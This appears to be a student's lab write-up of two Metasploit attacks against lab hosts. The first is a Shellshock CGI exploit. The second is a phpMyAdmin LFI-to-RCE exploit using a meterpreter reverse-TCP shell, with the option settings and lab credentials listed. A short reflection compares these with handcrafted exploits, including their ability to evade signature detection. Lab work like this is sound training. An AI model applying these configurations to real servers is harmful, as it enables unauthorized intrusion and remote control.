## Cupcake

We used 
~~~
exploit/multi/http/apache_mod_cgi_bash_env_exec
~~~
since the vulnerability we were targeting was shellshock CVE-2014-6271

Instructions we used was 
- set RHOSTS 10.0.5.21
- set TARGETURI /cgi-bin/test.sh
- set LHOST 10.0.17.36(my ip address)

## Nancurunir

We used
~~~
exploit/multi/http/phpmyadmin_lfi_rce
~~~

For the payload we chose 

~~~
php/meterpreter/reverse_tcp
~~~

Instructions we used were

- set RHOSTS 10.0.5.28
- set TARGETURI /phpmyadmin/ (this was found after using dirb and getting the exact trailing shalsh is really imporant)
- set USERNAME gandalf
- set PASSWORD shallnotpass

## Reflection

when using Metasploit its a lot faster and it does most of the hard parts for you and this can be good and bad since it does it for you it is easy to not understand what is happening and just let Metasploit do the attack for you and it is also really easy to switch between attacks if a system has multiple different vulnerability 

my hand crafted explooits take more time and understanding of the sytem since when i run into a problem its me who has to trouble shoot with all my understanding of the system but when using metasploit or a well known attack vector I can easily do research and find out why its not working but with this some problems arise such as evasion since my custom exploits can bypass signature based detection while metasploit cant. Overall my handcrafted exploits require me to have a deep understanding of the what im doing and what im pentesting but in todays world and with the rise of AI things like vibehacking make this effort seem worthless but in reality having that deep understanding will always be more useful and even while using AI/vibehacking and other tools a more knowledgeable person will be more successful.
